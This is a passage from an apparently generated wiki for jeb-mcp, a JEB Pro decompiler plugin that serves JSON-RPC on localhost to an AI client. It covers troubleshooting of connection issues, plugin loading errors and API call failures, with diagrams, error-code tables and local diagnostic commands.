The `MCPHTTPServer` class has `allow_reuse_address = False` ([jeb-mcp/src/jeb_mcp/MCP.py:260]()), preventing socket reuse without proper cleanup.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:259-320]()

### Problem 3: JEB Engines Not Initialized

**Symptom**: Connection succeeds but API calls fail with "Back-end engines not initialized"

**Cause**: The JEB Pro engines context is not available, typically if MCP.py is run before JEB fully initializes.

**Resolution**:

1. Close JEB Pro completely
2. Reopen JEB Pro
3. Wait for full startup (project loaded, UI responsive)
4. Execute **File → Scripts → MCP** again

This occurs when `CTX.getEnginesContext()` returns `None` ([jeb-mcp/src/jeb_mcp/MCP.py:362-366]()).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:361-366]()

### Problem 4: Firewall Blocking Localhost

**Symptom**: Connection timeout or "Connection refused" despite plugin running

**Cause**: Security software blocking localhost connections on port 16161.

**Resolution**:

1. **Check firewall logs** for blocked connections to 127.0.0.1:16161
2. **Add exception** for JEB Pro application or port 16161
3. **Verify loopback interface** is enabled:
   ```bash
   # Verify 127.0.0.1 is reachable
   ping 127.0.0.1
   ```

Since both processes use `127.0.0.1` (not `localhost`), DNS resolution is not a factor.

Sources: [jeb-mcp/src/jeb_mcp/server.py:18](), [jeb-mcp/src/jeb_mcp/MCP.py:264]()

## Diagnostic Procedures

### Step 1: Verify Plugin Running

Check JEB Pro console output for the startup message:

```
[MCP] Plugin loaded
[MCP] Plugin running
[MCP] Server started at http://127.0.0.1:16161
```

If these messages are absent, the plugin has not been executed successfully.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:820](), [jeb-mcp/src/jeb_mcp/MCP.py:826](), [jeb-mcp/src/jeb_mcp/MCP.py:303-305]()

### Step 2: Test Direct Connection

Use `curl` or similar tool to test the JSON-RPC endpoint directly:

```bash
curl -X POST http://127.0.0.1:16161/mcp \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"ping","params":[],"id":1}'
```

**Expected response**:
```json
{"jsonrpc":"2.0","result":"pong","id":1}
```

**Error responses**:
- `Connection refused`: Plugin not running
- `404 Not Found`: Wrong endpoint (should be `/mcp`)
- No response/timeout: Firewall or network issue

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:178-256](), [jeb-mcp/src/jeb_mcp/MCP.py:327-330]()

### Step 3: Check FastMCP Server Connection

Run the `check_connection` tool from the FastMCP server:

```bash
cd jeb-mcp/src/jeb_mcp
uv run server.py
```

Then from your AI client, invoke `check_connection()`. This tool specifically tests connectivity.

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-68]()

### Step 4: Review Thread Status

If the plugin appears to start but doesn't respond, check if the daemon thread is running:

```mermaid
stateDiagram-v2
    [*] --> Loaded: "MCP.__init__()"
    Loaded --> Starting: "MCP.run(ctx)"
    Starting --> ThreadCreated: "threading.Thread(target=_run_server)"
    ThreadCreated --> Binding: "HTTPServer((HOST, PORT))"
    
    Binding --> Running: "serve_forever()"
    Binding --> Failed: "OSError (port conflict)"
    
    Running --> Stopping: "MCP.term() or JEB shutdown"
    Failed --> [*]: "Thread exits"
    Stopping --> Cleanup: "server.shutdown()"
    Cleanup --> ThreadJoin: "thread.join()"
    ThreadJoin --> [*]
    
    note right of Running
        Daemon thread active
        Accepting connections
    end note
    
    note right of Failed
        self.running = False
        Thread terminated
    end note
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:272-320](), [jeb-mcp/src/jeb_mcp/MCP.py:817-830]()

The thread is created with `daemon = True` ([jeb-mcp/src/jeb_mcp/MCP.py:279]()), so it will not prevent JEB from exiting, but should remain active while JEB is running.

## Error Code Reference

### JSON-RPC Error Codes

| Code | Message | Cause | Resolution |
|------|---------|-------|------------|
| `-32700` | "Parse error: invalid JSON" | Malformed request body | Check `make_jsonrpc_request()` serialization |
| `-32700` | "Parse error: missing request body" | Empty POST body | Verify `Content-Length` header set |
| `-32600` | "Invalid Request" | Request not a JSON object | Ensure request is `dict` type |
| `-32600` | "Invalid JSON-RPC version" | Missing or wrong `"jsonrpc":"2.0"` | Check protocol compliance |
| `-32600` | "Method not specified" | No `"method"` field | Include method name in request |
| `-32601` | "Method '{name}' not found" | Invalid method name | Verify method registered with `@jsonrpc` |
| `-32602` | "Invalid params" | Argument count/names mismatch | Check method signature |
| `-32603` | "Internal error" | Exception in method handler | Review traceback in `error.data` |
| `-32098` | "Invalid endpoint" | Path is not `/mcp` | Use correct endpoint path |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:83-89](), [jeb-mcp/src/jeb_mcp/MCP.py:178-256]()

### HTTP-Level Errors

| Error | Typical Cause | Check |
|-------|---------------|-------|
| `Connection refused` | Plugin not started or port conflict | Verify plugin running |
| `Connection timeout` | Firewall or network issue | Test with `curl` |
| `Empty response` | Server crashed during request | Check JEB Pro console for exceptions |
| `404 Not Found` | Wrong endpoint path | Verify using `/mcp` not `/` |

Sources: [jeb-mcp/src/jeb_mcp/server.py:27-54]()

## Resolution Workflow

### Complete Diagnostic Workflow

```mermaid
flowchart TD
    Start["Connection failure reported"] --> CheckClient["Run check_connection()"]
    
    CheckClient -->|"Success"| NotConnectionIssue["Not a connection issue<br/>See API Call Failures"]
    CheckClient -->|"Failure"| CheckJEB["Is JEB Pro running?"]
    
    CheckJEB -->|No| StartJEB["Start JEB Pro application"]
    CheckJEB -->|Yes| CheckConsole["Check JEB console for<br/>'Server started' message"]
    
    StartJEB --> RunPlugin
    
    CheckConsole -->|"Present"| TestCurl["Test with curl command"]
    CheckConsole -->|"Absent"| RunPlugin["Execute File -> Scripts -> MCP"]
    
    RunPlugin --> WaitStart["Wait for startup message"]
    WaitStart -->|"Success"| Retry["Retry check_connection()"]
    WaitStart -->|"Port in use error"| CheckPort["Identify process on port 16161"]
    
    CheckPort --> KillProcess["Terminate conflicting process<br/>or restart JEB"]
    KillProcess --> Retry
    
    TestCurl -->|"Works"| ClientIssue["Problem in FastMCP server<br/>Check server.py logs"]
    TestCurl -->|"Fails"| FirewallCheck["Check firewall/security software"]
    
    FirewallCheck --> AddException["Add exception for port 16161"]
    AddException --> Retry
    
    Retry -->|"Success"| Resolved["Connection established"]
    Retry -->|"Still fails"| ReportBug["Report issue with logs"]
    
    NotConnectionIssue --> End["See section 8.3"]
    Resolved --> End
    ReportBug --> End
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:57-68](), [jeb-mcp/src/jeb_mcp/MCP.py:272-320]()

### Quick Resolution Checklist

1. ☐ JEB Pro is running
2. ☐ MCP.py plugin executed via **File → Scripts → MCP**
3. ☐ Console shows `[MCP] Server started at http://127.0.0.1:16161`
4. ☐ Port 16161 not blocked by another process
5. ☐ Firewall allows connections to 127.0.0.1:16161
6. ☐ FastMCP server can reach `http://127.0.0.1:16161/mcp`

If all items are checked and connection still fails, collect the following diagnostic information:

- JEB Pro console output (entire log from startup)
- FastMCP server output (`stderr` and `stdout`)
- Output of `curl http://127.0.0.1:16161/mcp -d '{"jsonrpc":"2.0","method":"ping","params":[],"id":1}'`
- Operating system and version
- JEB Pro version

Sources: [jeb-mcp/src/jeb_mcp/server.py:1-92](), [jeb-mcp/src/jeb_mcp/MCP.py:1-830]()

## Connection Lifecycle Management

### Normal Startup Sequence

| Step | Actor | Action | Code Reference |
|------|-------|--------|----------------|
| 1 | User | Start JEB Pro | N/A |
| 2 | User | Execute **File → Scripts → MCP** | [MCP.py:822-826]() |
| 3 | JEB | Call `MCP.run(ctx)` | [MCP.py:822-826]() |
| 4 | MCP.py | Store `ctx` in global `CTX` | [MCP.py:823-824]() |
| 5 | MCP.py | Call `self.server.start()` | [MCP.py:825]() |
| 6 | Server | Create daemon thread | [MCP.py:278-279]() |
| 7 | Server | Bind to 127.0.0.1:16161 | [MCP.py:299-301]() |
| 8 | Server | Start `serve_forever()` loop | [MCP.py:307]() |
| 9 | Console | Print startup message | [MCP.py:302-305]() |
| 10 | User | Start FastMCP server | Via `uv` command |
| 11 | FastMCP | Connection ready | Can call tools |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:272-320](), [jeb-mcp/src/jeb_mcp/MCP.py:817-830]()

### Graceful Shutdown Sequence

When JEB Pro closes or the user manually stops the plugin:

| Step | Actor | Action | Code Reference |
|------|-------|--------|----------------|
| 1 | JEB | Call `MCP.term()` | [MCP.py:828-829]() |
| 2 | MCP | Call `server.stop()` | [MCP.py:829]() |
| 3 | Server | Set `self.running = False` | [MCP.py:287]() |
| 4 | Server | Call `server.shutdown()` | [MCP.py:289]() |
| 5 | Server | Call `server.server_close()` | [MCP.py:290]() |
| 6 | Server | Wait for `thread.join()` | [MCP.py:292]() |
| 7 | Console | Print "Server stopped" | [MCP.py:294]() |

After shutdown, any FastMCP server connection attempts will fail with "Connection refused" until the plugin is restarted.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:283-294](), [jeb-mcp/src/jeb_mcp/MCP.py:828-829]()

## Advanced Troubleshooting

### Connection Persistence Issues

If connections work intermittently, check if:

1. **APK loading causes timeouts**: Large APK files may block the server thread during `getOrLoadApk()` ([jeb-mcp/src/jeb_mcp/MCP.py:361-403]()), causing connection timeouts
2. **Artifact queue full**: When the 10-artifact cache is full, unloading old artifacts may cause brief unresponsiveness ([jeb-mcp/src/jeb_mcp/MCP.py:380-390]())
3. **JEB GUI freezes**: The server runs on a daemon thread in the JEB process; if JEB hangs, the server becomes unresponsive

### Logging Connection Attempts

The `JSONRPCRequestHandler` suppresses HTTP logging ([jeb-mcp/src/jeb_mcp/MCP.py:254-256]()), so connection attempts are not logged. To enable logging for debugging:

1. Comment out the `log_message()` override in [MCP.py:254-256]()
2. Restart the plugin
3. Connection attempts will appear in JEB console

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:254-256](), [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

### Testing Without FastMCP

To isolate whether the issue is in FastMCP or the plugin, test the plugin directly using Python:

```python
import http.client
import json

conn = http.client.HTTPConnection("localhost", 16161)
request = {
    "jsonrpc": "2.0",
    "method": "ping",
    "params": [],
    "id": 1
}
conn.request("POST", "/mcp", json.dumps(request), {"Content-Type": "application/json"})
response = conn.getresponse()
print(response.status, response.read().decode())
conn.close()
```

Expected output: `200 {"jsonrpc":"2.0","result":"pong","id":1}`

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

# Page: Plugin Loading Errors

# Plugin Loading Errors

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)

</details>



This page documents common issues encountered when attempting to load and execute the MCP.py plugin within JEB Pro's script execution environment. These errors occur during the plugin initialization phase, before the JSON-RPC server starts.

For runtime connection issues after the plugin has successfully loaded, see [Connection Issues](#8.1). For API call failures during normal operation, see [API Call Failures](#8.3). For general installation guidance, see [Installation and Setup](#2.1).

---

## Overview of Plugin Loading Process

The MCP.py plugin must be manually loaded and executed through JEB Pro's script interface. Understanding this process helps diagnose loading failures.

**Plugin Loading Flow with Failure Points**

```mermaid
flowchart TD
    Start["User opens JEB Pro"] --> SelectScript["User navigates to<br/>File → Scripts → Scripts selector..."]
    SelectScript --> ScriptDialog["JEB displays script selection dialog"]
    ScriptDialog --> UserSelectFile["User selects MCP.py file"]
    
    UserSelectFile --> CheckPath{"Does MCP.py exist<br/>in selected location?"}
    CheckPath -->|No| ErrorNotFound["Error: Script file not found"]
    CheckPath -->|Yes| LoadFile["JEB loads MCP.py into Jython"]
    
    LoadFile --> ParseScript{"Can Jython parse<br/>Python 2.7 syntax?"}
    ParseScript -->|No| ErrorSyntax["SyntaxError:<br/>Invalid Python 2.7 syntax"]
    ParseScript -->|Yes| ImportJEB{"Can import<br/>com.pnfsoftware.jeb.*?"}
    
    ImportJEB -->|No| ErrorImport["ImportError:<br/>JEB APIs not available"]
    ImportJEB -->|Yes| ImportStd{"Can import<br/>standard libs?"}
    
    ImportStd -->|No| ErrorStdLib["ImportError:<br/>Missing stdlib module"]
    ImportStd -->|Yes| InstantiateClass{"Can instantiate<br/>MCP class?"}
    
    InstantiateClass -->|No| ErrorInit["Error in __init__:<br/>Check line 818-820"]
    InstantiateClass -->|Yes| CallRun["JEB calls run(ctx)"]
    
    CallRun --> StartServer{"Can start HTTP<br/>server on 16161?"}
    StartServer -->|Port in use| ErrorPort["OSError: Port 16161<br/>already in use"]
    StartServer -->|Success| Success["Output: [MCP] Server started<br/>at http://127.0.0.1:16161"]
    
    ErrorNotFound --> End["Plugin not loaded"]
    ErrorSyntax --> End
    ErrorImport --> End
    ErrorStdLib --> End
    ErrorInit --> End
    ErrorPort --> PartialSuccess["Plugin loaded but<br/>server not started"]
    Success --> Running["Plugin running"]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:1-830](), [README.md:16-22]()

---

## Prerequisites for Successful Loading

The following conditions must be met for MCP.py to load successfully:

| Requirement | Description | Verification Method |
|------------|-------------|---------------------|
| **JEB Pro Installation** | Valid JEB Pro with decompiler license | Launch JEB Pro GUI successfully |
| **Script Location** | MCP.py in `$JEB_INSTALL_DIR/scripts/` or accessible path | Check file exists at expected location |
| **Jython Environment** | JEB's embedded Jython 2.7 interpreter | Runs automatically with JEB |
| **JEB APIs Available** | `com.pnfsoftware.jeb.*` packages loaded | Test with simple script importing these |
| **Port 16161 Free** | No other process listening on localhost:16161 | `netstat -an \| grep 16161` or `lsof -i :16161` |

**Sources:** [README.md:16-17](), [jeb-mcp/src/jeb_mcp/MCP.py:8-21]()

---

## Common Error Categories

### Error Category 1: Script File Not Found

**Symptoms:**
- JEB's script selector dialog shows empty or doesn't display MCP.py
- Error message: "Script file not found" or similar
- Script selector can't locate the file

**Root Causes:**
- MCP.py not copied to JEB scripts directory
- Incorrect path specified in script selector
- File permissions prevent JEB from reading the file
- File extension is not `.py`

**Diagnostic Steps:**

```mermaid
flowchart LR
    Start["Script not visible"] --> CheckExists{"Does file exist at<br/>$JEB_INSTALL_DIR/scripts/MCP.py?"}
    CheckExists -->|No| CopyFile["Copy MCP.py to<br/>correct location"]
    CheckExists -->|Yes| CheckPerms{"Can JEB process<br/>read the file?"}
    CheckPerms -->|No| FixPerms["Fix file permissions:<br/>chmod 644 MCP.py"]
    CheckPerms -->|Yes| CheckExt{"Is file extension .py?"}
    CheckExt -->|No| Rename["Rename to MCP.py"]
    CheckExt -->|Yes| CheckDialog["Try manual file<br/>browser in script selector"]
```

**Solution:**

1. Locate your JEB Pro installation directory (e.g., `/opt/jeb/` or `C:\Program Files\JEB\`)
2. Find the `scripts` subdirectory
3. Copy `MCP.py` from `jeb-mcp/src/jeb_mcp/MCP.py` to this location
4. Verify file permissions allow reading (Linux/macOS: `chmod 644 MCP.py`)
5. Restart JEB Pro and try the script selector again

**Sources:** [README.md:16](), [jeb-mcp/src/jeb_mcp/MCP.py:1]()

---

### Error Category 2: Python Syntax Errors

**Symptoms:**
- Error message during loading: `SyntaxError` with line number
- JEB reports syntax error in Jython console
- Plugin fails to load immediately

**Root Causes:**
- Python 3 syntax accidentally introduced into MCP.py
- File corruption during copy
- Encoding issues with special characters
- Line ending problems (CRLF vs LF)

**Key Python 2.7 Compatibility Requirements:**

The MCP.py plugin must adhere to Python 2.7/Jython syntax rules:

| Feature | Python 2.7 (Jython) | Python 3 (Invalid) |
|---------|---------------------|-------------------|
| **Print statement** | `print "[MCP] Message"` | `print("[MCP] Message")` (works in both) |
| **String formatting** | `"Value: {0}".format(x)` | ✓ Same |
| **Exception handling** | `except ValueError:` | ✓ Same |
| **HTTP server** | `import BaseHTTPServer` | `import http.server` ❌ |
| **URL parsing** | `from urlparse import urlparse` | `from urllib.parse import urlparse` ❌ |
| **Dictionary methods** | `.items()` returns list | `.items()` returns view ⚠️ |
| **Integer division** | `/` is floor division | `/` is true division ⚠️ |

**Critical Imports in MCP.py:**

[jeb-mcp/src/jeb_mcp/MCP.py:22-23]() - Uses Python 2.7 `urlparse` module:
```python
from urlparse import urlparse
```

[jeb-mcp/src/jeb_mcp/MCP.py:80]() - Uses Python 2.7 `BaseHTTPServer` module:
```python
import BaseHTTPServer
```

**Solution:**

1. Do not modify MCP.py unless familiar with Python 2.7 constraints
2. If you've edited the file, compare with original version
3. Ensure file is saved with UTF-8 encoding without BOM
4. Check line endings are Unix-style (LF) not Windows (CRLF)
5. Re-download clean copy if corruption suspected

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:22-23](), [jeb-mcp/src/jeb_mcp/MCP.py:80]()

---

### Error Category 3: Import Errors - JEB APIs

**Symptoms:**
- Error message: `ImportError: No module named com.pnfsoftware.jeb`
- Error occurs when loading imports at top of MCP.py
- Plugin fails immediately after syntax parsing

**Root Causes:**
- JEB Pro not properly initialized before running script
- Incorrect JEB Pro version (missing required APIs)
- Script executed outside JEB environment (e.g., standalone Python)
- JEB Pro license issue preventing full API access

**Required JEB Imports:**

[jeb-mcp/src/jeb_mcp/MCP.py:8-20]() lists all required JEB API imports:

```python
from com.pnfsoftware.jeb.client.api import IScript
from com.pnfsoftware.jeb.core import Artifact, RuntimeProjectUtil
from com.pnfsoftware.jeb.core.actions import (
    ActionContext,
    ActionOverridesData,
    Actions,
    ActionXrefsData,
)
from com.pnfsoftware.jeb.core.input import FileInput
from com.pnfsoftware.jeb.core.output.text import TextDocumentUtil
from com.pnfsoftware.jeb.core.units.code.android import IApkUnit
from com.pnfsoftware.jeb.core.util import DecompilerHelper
from java.io import File
```

**Diagnostic Process:**

```mermaid
flowchart TD
    Error["ImportError for JEB modules"] --> CheckJEB{"Is JEB Pro<br/>fully started?"}
    CheckJEB -->|No| WaitStart["Wait for JEB GUI<br/>to fully load"]
    CheckJEB -->|Yes| CheckLicense{"Is JEB license<br/>valid and active?"}
    CheckLicense -->|No| FixLicense["Activate or renew<br/>JEB Pro license"]
    CheckLicense -->|Yes| TestScript["Test with minimal<br/>script importing IScript"]
    TestScript --> Works{"Minimal script<br/>imports successfully?"}
    Works -->|No| Reinstall["Reinstall or repair<br/>JEB Pro installation"]
    Works -->|Yes| CheckVersion["Verify JEB version<br/>supports all APIs"]
```

**Solution:**

1. **Verify JEB is fully started:** Wait for main GUI to be completely loaded before running script
2. **Test with minimal script:** Create test script that only imports `IScript`:
   ```python
   from com.pnfsoftware.jeb.client.api import IScript
   class Test(IScript):
       def run(self, ctx):
           print("JEB APIs available")
   ```
3. **Check JEB version:** Ensure JEB Pro version is recent (2023+) and has Android analysis support
4. **Verify license:** Check JEB's Help → About for license status
5. **Do not run outside JEB:** Never execute MCP.py with standalone Python/Jython - it must run within JEB

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:8-20]()

---

### Error Category 4: Import Errors - Standard Library

**Symptoms:**
- Error message: `ImportError: No module named json` or similar
- Error occurs after JEB imports succeed
- Specific Python 2.7 standard library modules missing

**Root Causes:**
- Incomplete Jython installation bundled with JEB
- Required modules not included in JEB's Jython distribution
- Jython version incompatibility

**Standard Library Dependencies in MCP.py:**

| Module | Line | Purpose | Jython Availability |
|--------|------|---------|-------------------|
| `json` | [MCP.py:3]() | JSON serialization for RPC | ✓ Standard |
| `os` | [MCP.py:4]() | File path checking | ✓ Standard |
| `threading` | [MCP.py:5]() | Server thread management | ✓ Standard |
| `traceback` | [MCP.py:6]() | Error reporting | ✓ Standard |
| `urlparse` | [MCP.py:23]() | URL parsing for endpoints | ✓ Standard |
| `BaseHTTPServer` | [MCP.py:80]() | HTTP server implementation | ✓ Standard |

All modules used by MCP.py are part of Python 2.7's standard library and should be available in any Jython 2.7 distribution.

**Solution:**

1. This error is extremely rare with official JEB installations
2. Verify JEB installation is complete and not corrupted
3. Check JEB's log files for Jython initialization errors
4. As last resort, reinstall JEB Pro

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:3-6](), [jeb-mcp/src/jeb_mcp/MCP.py:23](), [jeb-mcp/src/jeb_mcp/MCP.py:80]()

---

### Error Category 5: Class Instantiation Errors

**Symptoms:**
- Error during `MCP.__init__()` execution
- Error message references line 818-820 in MCP.py
- Script loads but fails to create plugin instance

**Root Causes:**
- Error in `Server.__init__()` called from `MCP.__init__()`
- Race condition or threading issue
- Memory allocation failure

**MCP Class Initialization:**

[jeb-mcp/src/jeb_mcp/MCP.py:817-820]() shows the initialization:

```python
class MCP(IScript):
    def __init__(self):
        self.server = Server()
        print("[MCP] Plugin loaded")
```

[jeb-mcp/src/jeb_mcp/MCP.py:267-270]() shows `Server.__init__()`:

```python
def __init__(self):
    self.server = None
    self.server_thread = None
    self.running = False
```

**Diagnostic Steps:**

```mermaid
flowchart TD
    Error["Error in __init__"] --> CheckOutput{"Which print<br/>statement appears?"}
    CheckOutput -->|No output| ServerInit["Error in<br/>Server.__init__"]
    CheckOutput -->|Plugin loaded| RunMethod["Error in<br/>run() method instead"]
    ServerInit --> CheckMem{"Sufficient memory<br/>available?"}
    CheckMem -->|No| IncreaseHeap["Increase JEB heap size"]
    CheckMem -->|Yes| BugReport["Report bug with<br/>full error trace"]
```

**Solution:**

1. Check JEB's console output for full error traceback
2. If error mentions memory, increase JEB's heap size in launch configuration
3. Try restarting JEB Pro completely
4. If problem persists, this indicates a bug - report with full traceback

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:817-820](), [jeb-mcp/src/jeb_mcp/MCP.py:267-270]()

---

### Error Category 6: Port Already in Use

**Symptoms:**
- Output: `[MCP] Plugin loaded` followed by `[MCP] Plugin running`
- Then error: `[MCP] Error: Port 13337 is already in use` (note: error message bug - actual port is 16161)
- Server fails to start but plugin loads successfully

**Root Causes:**
- Another instance of MCP.py already running in same JEB session
- Another application listening on port 16161
- Previous JEB session didn't clean up properly

**Port Binding Logic:**

[jeb-mcp/src/jeb_mcp/MCP.py:296-315]() shows port binding and error handling:

```python
def _run_server(self):
    try:
        self.server = MCPHTTPServer(
            (Server.HOST, Server.PORT), JSONRPCRequestHandler
        )
        print("[MCP] Server started at http://{0}:{1}".format(
            Server.HOST, Server.PORT
        ))
        self.server.serve_forever()
    except OSError as e:
        if e.errno == 98 or e.errno == 10048:  # Port already in use
            print("[MCP] Error: Port 13337 is already in use")  # BUG: Wrong port in message
        else:
            print("[MCP] Server error: {0}".format(e))
```

[jeb-mcp/src/jeb_mcp/MCP.py:264-265]() defines the actual port:

```python
HOST = "127.0.0.1"
PORT = 16161
```

**Note:** There is a bug in the error message at line 312 - it reports port 13337 instead of the actual port 16161.

**Diagnostic Commands:**

Check if port 16161 is in use:

**Linux/macOS:**
```bash
lsof -i :16161
netstat -an | grep 16161
```

**Windows:**
```bash
netstat -ano | findstr 16161
```

**Solution:**

1. **Kill existing MCP.py instance:**
   - If you've already run the script in this JEB session, restart JEB Pro
   - Check Task Manager/Activity Monitor for orphaned Java processes

2. **Find and stop conflicting process:**
   - Use diagnostic commands above to identify process using port 16161
   - Kill that process if it's not needed
   - If it's critical, you can modify `Server.PORT` to use a different port (requires changing both [MCP.py:265]() and FastMCP server connection)

3. **Enable port reuse (advanced):**
   - [MCP.py:260]() has `allow_reuse_address = False`
   - Change to `True` to allow immediate reuse after shutdown
   - Only do this if you understand the implications

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:264-265](), [jeb-mcp/src/jeb_mcp/MCP.py:296-315](), [jeb-mcp/src/jeb_mcp/MCP.py:260]()

---

## Expected Success Output

When MCP.py loads successfully, you should see this exact sequence in JEB's console:

```
[MCP] Plugin loaded
[MCP] Plugin running
[MCP] Server started at http://127.0.0.1:16161
```

**Output Source Locations:**

```mermaid
flowchart LR
    Init["MCP.__init__<br/>(line 820)"] -->|prints| Loaded["[MCP] Plugin loaded"]
    Run["MCP.run(ctx)<br/>(line 826)"] -->|prints| Running["[MCP] Plugin running"]
    Thread["Server._run_server<br/>(line 303-305)"] -->|prints| Started["[MCP] Server started<br/>at http://127.0.0.1:16161"]
    
    Init -.->|"instantiates"| Server["Server instance"]
    Run -.->|"calls"| Start["server.start()"]
    Start -.->|"spawns"| Thread
```

If any of these three messages is missing, consult the corresponding error category above.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:820](), [jeb-mcp/src/jeb_mcp/MCP.py:826](), [jeb-mcp/src/jeb_mcp/MCP.py:303-305](), [README.md:18-22]()

---

## Advanced Troubleshooting: Manual Execution Test

If you're experiencing persistent loading issues, you can test JEB's Jython environment directly:

1. Create a minimal test script `test_jeb.py`:
   ```python
   from com.pnfsoftware.jeb.client.api import IScript
   
   class TestScript(IScript):
       def run(self, ctx):
           print("=== JEB Environment Test ===")
           print("Context:", ctx)
           print("Engines:", ctx.getEnginesContext())
           
           # Test imports
           try:
               import json
               print("json: OK")
           except ImportError as e:
               print("json: FAIL -", e)
               
           try:
               from urlparse import urlparse
               print("urlparse: OK")
           except ImportError as e:
               print("urlparse: FAIL -", e)
               
           try:
               import BaseHTTPServer
               print("BaseHTTPServer: OK")
           except ImportError as e:
               print("BaseHTTPServer: FAIL -", e)
               
           print("=== Test Complete ===")
   ```

2. Place this in JEB's scripts directory
3. Execute via File → Scripts → Scripts selector
4. If any imports fail, your Jython environment has issues

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:817-826]()

---

## Error Reference Table

Quick reference for error messages and solutions:

| Error Message | Category | Primary Solution | Documentation |
|--------------|----------|------------------|---------------|
| Script file not found | File Location | Copy MCP.py to scripts directory | See "Error Category 1" |
| SyntaxError: ... | Python Syntax | Re-download clean copy | See "Error Category 2" |
| ImportError: com.pnfsoftware.jeb | JEB APIs | Verify JEB fully started and licensed | See "Error Category 3" |
| ImportError: json/os/threading | Standard Library | Reinstall JEB (rare) | See "Error Category 4" |
| Error in __init__ | Initialization | Check memory, restart JEB | See "Error Category 5" |
| Port 13337 already in use | Port Conflict | Kill process on port 16161 | See "Error Category 6" |
| No output at all | Multiple Possible | Start with file location check | Work through categories 1-6 |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:1-830](), [README.md:16-22]()

---

## Related Troubleshooting Pages

- **[Connection Issues](#8.1)** - For problems connecting FastMCP server to the plugin after successful loading
- **[API Call Failures](#8.3)** - For errors during normal operation after plugin is running
- **[Installation and Setup](#2.1)** - For initial setup instructions
- **[Plugin Lifecycle](#2.4)** - For understanding the plugin's startup and shutdown behavior

---

# Page: API Call Failures

# API Call Failures

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page covers troubleshooting failed API calls after the FastMCP server has successfully connected to the JEB plugin. These failures occur during actual method invocations and typically involve incorrect parameters, missing entities, or decompilation issues.

For connection problems between FastMCP and the JEB plugin, see [Connection Issues](#8.1). For issues loading the MCP.py plugin in JEB Pro, see [Plugin Loading Errors](#8.2).

---

## JSON-RPC Error Code Reference

The system uses standard JSON-RPC 2.0 error codes plus custom codes for specific failure scenarios:

| Error Code | Error Name | Cause | Relevant Code |
|------------|-----------|-------|---------------|
| `-32700` | Parse error | Invalid JSON in request body | [jeb-mcp/src/jeb_mcp/MCP.py:189-200]() |
| `-32600` | Invalid Request | Missing `jsonrpc` field or invalid structure | [jeb-mcp/src/jeb_mcp/MCP.py:209-214]() |
| `-32601` | Method not found | Called method does not exist in `rpc_registry` | [jeb-mcp/src/jeb_mcp/MCP.py:100-101]() |
| `-32602` | Invalid params | Parameter count/names don't match method signature | [jeb-mcp/src/jeb_mcp/MCP.py:112-138]() |
| `-32603` | Internal error | Unhandled exception in method implementation | [jeb-mcp/src/jeb_mcp/MCP.py:226-232]() |
| `-32098` | Invalid endpoint | Request sent to wrong path (not `/mcp`) | [jeb-mcp/src/jeb_mcp/MCP.py:182-184]() |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:83-257]()

---

## Error Flow Architecture

```mermaid
graph TB
    Client["FastMCP Client<br/>(server.py)"]
    HTTP["HTTP POST to<br/>127.0.0.1:16161/mcp"]
    Handler["JSONRPCRequestHandler<br/>.do_POST()"]
    Dispatcher["RPCRegistry<br/>.dispatch()"]
    Method["@jsonrpc decorated<br/>method (e.g., get_method_decompiled_code)"]
    JEB["JEB Core APIs"]
    
    Client -->|JSON-RPC request| HTTP
    HTTP --> Handler
    Handler -->|Parse JSON| ValidateJSON{Valid<br/>JSON?}
    ValidateJSON -->|No| Error32700["Error -32700<br/>Parse error"]
    ValidateJSON -->|Yes| ValidateRPC{Valid<br/>JSON-RPC?}
    ValidateRPC -->|No| Error32600["Error -32600<br/>Invalid Request"]
    ValidateRPC -->|Yes| Dispatcher
    
    Dispatcher --> MethodExists{Method<br/>exists?}
    MethodExists -->|No| Error32601["Error -32601<br/>Method not found"]
    MethodExists -->|Yes| ValidateParams{Params<br/>valid?}
    ValidateParams -->|No| Error32602["Error -32602<br/>Invalid params"]
    ValidateParams -->|Yes| Method
    
    Method --> FileCheck{File<br/>exists?}
    FileCheck -->|No| ErrorFile["Exception:<br/>File not found"]
    FileCheck -->|Yes| JEB
    
    JEB --> EntityCheck{Entity<br/>found?}
    EntityCheck -->|No| ErrorEntity["Return None or<br/>raise Exception"]
    EntityCheck -->|Yes| DecompileCheck{Decompile<br/>success?}
    DecompileCheck -->|No| ErrorDecompile["Print error,<br/>return None"]
    DecompileCheck -->|Yes| Success["Return result"]
    
    ErrorFile --> Error32603["Error -32603<br/>Internal error"]
    ErrorEntity --> Error32603
    ErrorDecompile --> Success
    
    Error32700 --> Response["JSON-RPC error<br/>response"]
    Error32600 --> Response
    Error32601 --> Response
    Error32602 --> Response
    Error32603 --> Response
    Success --> Response
    
    Response --> Client
```

